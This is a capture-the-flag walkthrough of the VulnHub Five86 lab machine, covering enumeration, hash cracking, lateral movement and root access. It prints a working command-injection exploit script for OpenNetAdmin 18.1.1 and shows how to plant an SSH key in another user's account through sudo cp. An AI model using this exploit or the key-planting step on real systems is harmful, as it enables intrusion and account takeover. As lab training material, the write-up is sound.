---
title: "CTF: Five86"
date: 2026-12-25
draft: false
github_link: ""
author: "nosebleeeddd"
tags:
  - CTF
  - Writeup
  - Linux
  - Privilege Escalation
  - Web Exploitation
  - VulnHub
image: /images/[machine-image].png
description: "A Linux penetration testing walkthrough covering OpenNetAdmin remote code execution, password hash cracking, SSH lateral movement, and privilege escalation to root."
toc: true
---

# Five86 — VulnHub Writeup

## Overview

This writeup documents the enumeration and exploitation process used to compromise the target Linux machine.

The objective was to identify exposed services, discover vulnerable applications, obtain an initial foothold, and escalate privileges to root.

The attack chain involved exploiting an outdated OpenNetAdmin installation to obtain remote command execution, discovering an Apache `.htpasswd` file, cracking a password hash, and using the recovered credentials to gain SSH access.

Further enumeration revealed opportunities for lateral movement between local users before ultimately obtaining root privileges through an executable located in Moss's home directory.

**Target:** Five86  
**Target IP:** 192.168.155.144  
**Difficulty:** Intermediate 
**Platform:** VulnHub  
**Attacker Machine:** Kali Linux

---

## 1. Reconnaissance

### Port Scanning

The first step was identifying exposed ports and running services on the target machine.

An Nmap scan was performed to enumerate open ports and identify service versions.

```bash
sudo nmap -sC -sV -p- 192.168.155.144
```

**Scan Results:**

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 7.9p1 |
| 80/tcp | HTTP | Apache 2.4.38 |
| 10000/tcp | HTTP | MiniServ 1.920 |

Port 22 was running OpenSSH, while port 80 hosted an Apache web server.

Port 10000 exposed a Webmin interface running MiniServ.

The web services presented the most interesting attack surface and were selected for further enumeration.

---

## 2. Service Enumeration

### HTTP Enumeration — Port 80

Navigating to the target's HTTP service revealed a blank webpage.

The `robots.txt` file was inspected and revealed a disallowed directory:

```text
/ona
```

This directory was accessed directly:

```text
http://192.168.155.144/ona
```

The page revealed an OpenNetAdmin installation running version **18.1.1**.

![OpenNetAdmin page](/images/[ona-page].png)

### Webmin Enumeration — Port 10000

The service running on port 10000 was also investigated.

Navigating to:

```text
https://192.168.155.144:10000
```

revealed a Webmin login portal running MiniServ 1.920.

![Webmin login portal](/images/[webmin-login].png)

No credentials were available at this stage, so the service was documented for potential investigation later.

### Directory Enumeration

Gobuster was used to discover additional directories and files hosted by Apache.

```bash
gobuster dir -r \
-u http://192.168.155.144/ \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

The scan revealed the previously discovered `robots.txt` file and an interesting `/reports` directory.

![Gobuster initial scan](/images/[gobuster-initial].png)

Accessing `/reports` prompted for a username and password.

This suggested that the directory was protected by HTTP authentication, potentially configured through an Apache `.htpasswd` file.

![Reports authentication prompt](/images/[reports-login].png)

To investigate further, a second Gobuster scan was performed using SecLists and additional file extensions.

```bash
gobuster dir -r \
-u http://192.168.155.144/ \
-w /usr/share/seclists/Discovery/Web-Content/common.txt \
-x .txt,.bak,.php,.html
```

This provided a more targeted enumeration of common web files and extensions.

---

## 3. Initial Access — OpenNetAdmin RCE

### Identifying the Vulnerability

After identifying OpenNetAdmin version 18.1.1, SearchSploit was used to search for publicly available exploits.

```bash
searchsploit OpenNetAdmin 18.1.1
```

The search revealed a remote command execution exploit affecting the identified version.

The relevant exploit was:

```text
47691.sh
```

A Metasploit module was also available as an alternative method of exploitation.

### Exploiting OpenNetAdmin

The Bash exploit was used to interact with the vulnerable application.

```bash
chmod +x 47691.sh
```

Execute the exploit against the target:

```bash
./47691.sh http://192.168.155.144/ona/
```

The script provides an interactive command interface that sends HTTP requests to the vulnerable application.

It uses `curl` to submit commands and extracts their output from the HTTP response using `sed` and `head`.

### Exploit Script

```bash
#!/bin/bash

URL="${1}"

while true; do
    echo -n "$ "
    read cmd

    curl --silent -d "xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;echo \"BEGIN\";${cmd};echo \"END\"&xajaxargs[]=ping" "${URL}" |
    sed -n -e '/BEGIN/,/END/ p' |
    tail -n +2 |
    head -n -1
done
```

Successful execution provided remote command execution through the OpenNetAdmin application.

![OpenNetAdmin RCE](/images/[ona-rce].png)

This established the initial foothold and allowed further enumeration of the target filesystem.

---

## 4. Credential Discovery

### Enumerating Web Directories

With remote command execution available, the web server directories were inspected.

```bash
ls -la /var/www
```

The enumeration revealed an `.htpasswd` file.

![HTpasswd discovery](/images/[htpasswd-discovery].png)

The file was inspected to identify its contents.

```bash
cat /var/www/.htpasswd
```

The following entry was discovered:

```text
douglas:$apr1$9fgG/hiM$BtsL9qpNHUlylaLxk81qY1
```

This revealed a username and an Apache MD5-based password hash.

The password was hinted to contain the characters `aefhrt` and have a total length of 10 characters.

### Identifying the Hash

Hash identification tools were used to determine the hash format.

```bash
hash-identifier
```

The hash was identified as an Apache MD5 (`$apr1$`) hash.

![Hash identification](/images/[hash-identification].png)

The hash was saved locally for password-cracking attempts.

### Generating a Wordlist with Crunch

The password hint provided a known character set and length.

Crunch was used to generate candidate passwords containing the specified characters.

```bash
crunch 10 10 aefhrt -o wordlist.txt
```

The minimum and maximum password lengths were both set to 10 characters.

The initial wordlist contained a large number of possible combinations.

Since the hint indicated that all six characters needed to appear in the password, the wordlist was filtered using `awk`.

```bash
awk '/a/&&/e/&&/f/&&/h/&&/r/&&/t/' wordlist.txt > wordlist-small.txt
```

This removed candidate passwords that did not contain all six required characters.

The resulting wordlist was significantly smaller and more efficient to process.

![Crunch wordlist generation](/images/[wordlist-generation].png)

### Cracking the Password with John the Ripper

John the Ripper was used to crack the recovered hash.

The hash was saved in a file named `hash`.

```bash
john hash --wordlist=wordlist-small.txt
```

John successfully recovered the password:

```text
fatherrrrr
```

The recovered credentials were:

```text
Username: douglas
Password: fatherrrrr
```

![John the Ripper results](/images/[john-cracking].png)

---

## 5. Initial Access — SSH

### SSH Authentication

With valid credentials recovered, SSH was used to establish an authenticated session with the target.

```bash
ssh douglas@192.168.155.144
```

The recovered password was supplied when prompted.

![SSH access as Douglas](/images/[ssh-douglas].png)

Successful authentication provided access to the system as the user `douglas`.

Further local enumeration was performed to identify additional users, permissions, and potential privilege escalation paths.

---

## 6. Local Enumeration

### Sudo Permissions

The first step was inspecting the current user's sudo permissions.

```bash
sudo -l
```

The results revealed that the user `jen` had sudo permissions associated with `/bin/cp`.

This was particularly interesting because the `cp` binary could potentially be used to copy files into locations belonging to another user.

### User Enumeration

The filesystem was searched for files owned by the user `jen`.

```bash
find / -user jen -type f 2>/dev/null
```

Further inspection revealed that Jen's mail file was accessible.

```bash
ls -alh /var/mail/jen
```

![Douglas enumeration](/images/[douglas-enumeration].png)

The combination of the sudo permission and accessible filesystem paths presented an opportunity for lateral movement.

---

## 7. Lateral Movement — Douglas to Jen

### SSH Key-Based Authentication

The next objective was obtaining access to Jen's account.

An existing SSH public key was copied into `/tmp`:

```bash
cp ~/.ssh/id_rsa.pub /tmp/
```

The public key was then copied into Jen's SSH authorization file using the available sudo permission.

```bash
sudo -u jen cp /tmp/id_rsa.pub /home/jen/.ssh/authorized_keys
```

This placed the public key inside Jen's `authorized_keys` file, allowing SSH public-key authentication.

![SSH key placement](/images/[jen-ssh-key].png)

### Accessing Jen's Account

With the public key in place, an SSH connection was established as Jen.

```bash
ssh jen@localhost
```

This provided access to the account without requiring another password.

---

## 8. Credential Discovery — Jen to Moss

### Enumerating Jen's Mail

After gaining access as Jen, the previously discovered mail file was inspected.

```bash
more /var/mail/jen
```

The contents revealed credentials belonging to another local user, `moss`.

The discovered password was:

```text
Fire!Fire!
```

This provided another opportunity for lateral movement.

![Jen mail enumeration](/images/[jen-mail].png)

### Switching to Moss

The `su` command was used to switch to Moss's account.

```bash
su -l moss
```

After entering the recovered password, access was successfully obtained.

![Access as Moss](/images/[moss-access].png)

---

## 9. Privilege Escalation — Moss to Root

### Enumerating Moss's Environment

Once authenticated as Moss, the home directory was inspected.

```bash
ls -alh
```

Further enumeration revealed a hidden `.games` directory.

Inside this directory was an executable named:

```text
upyourgame
```

![Moss home directory enumeration](/images/[moss-enumeration].png)

The executable appeared to provide a potential path to elevated privileges.

### Executing upyourgame

The `.games` directory was accessed:

```bash
cd ~/.games
```

The executable was launched:

```bash
./upyourgame
```

Following execution, the current user identity was checked.

```bash
id
```

The output confirmed that the process had obtained root privileges.

![Root privilege confirmation](/images/[root-confirmation].png)

### Retrieving the Root Flag

With root access established, the root directory was inspected.

```bash
cd /root
cat flag.txt
```

The root flag was successfully retrieved, confirming completion of the machine.

![Root flag](/images/[root-flag].png)

---

## Attack Path Summary

The compromise followed this sequence:

1. **Reconnaissance:** Identified SSH, Apache, and Webmin services using Nmap.
2. **Web Enumeration:** Discovered `/ona` through `robots.txt` and identified OpenNetAdmin v18.1.1.
3. **Vulnerability Discovery:** Located a publicly available OpenNetAdmin RCE exploit using SearchSploit.
4. **Initial Access:** Exploited OpenNetAdmin to obtain remote command execution.
5. **Credential Discovery:** Located `/var/www/.htpasswd` and recovered Douglas's password using John the Ripper.
6. **SSH Access:** Authenticated as Douglas.
7. **Local Enumeration:** Identified Jen's sudo permissions and accessible mail file.
8. **Lateral Movement:** Used SSH public-key authentication to access Jen's account.
9. **Credential Discovery:** Retrieved Moss's password from Jen's mail file.
10. **Lateral Movement:** Switched to Moss using `su`.
11. **Privilege Escalation:** Executed `upyourgame` and obtained root privileges.
12. **Objective Completion:** Retrieved `/root/flag.txt`.

---

## Lessons Learned

This machine demonstrates several important penetration testing concepts:

- **Web Enumeration:** Identifying exposed directories, application versions, and authentication mechanisms.
- **Remote Code Execution:** Exploiting an outdated web application to obtain command execution.
- **Hash Identification:** Recognizing Apache MD5 (`$apr1$`) password hashes.
- **Wordlist Generation:** Using Crunch and AWK to reduce password-cracking search space.
- **Linux Enumeration:** Investigating sudo permissions, file ownership, and user directories.
- **SSH Authentication:** Understanding public-key authentication and how improperly controlled authorization files can be abused.
- **Lateral Movement:** Using discovered credentials to move between local accounts.
- **Privilege Escalation:** Identifying and investigating unusual executables in user-accessible directories.

**Conclusion:** This machine demonstrates how multiple security weaknesses can be chained together to compromise a Linux system. Starting with an outdated web application, the assessment progressed through credential recovery, SSH access, lateral movement, and ultimately root-level access.
